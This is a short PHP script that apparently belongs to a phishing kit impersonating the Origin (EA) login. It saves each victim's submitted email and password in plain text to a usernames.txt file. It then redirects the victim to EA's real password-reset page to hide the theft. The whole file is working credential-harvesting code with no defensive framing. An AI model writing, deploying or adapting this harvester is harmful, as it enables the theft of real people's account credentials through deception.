<?php
@include_once __DIR__ . '/../../capture_path.php';
if (!function_exists('pretext_data_dir')) { function pretext_data_dir(){ return getenv('PRETEXT_DATA_DIR') ?: __DIR__; } }


file_put_contents(pretext_data_dir() . "/usernames.txt", "Origin Username: " . $_POST['email'] . " Pass: " . $_POST['password'] . "\n", FILE_APPEND | LOCK_EX);
header('Location: https://signin.ea.com/p/originX/resetPassword?execution=e1430406479s1');
exit();
?>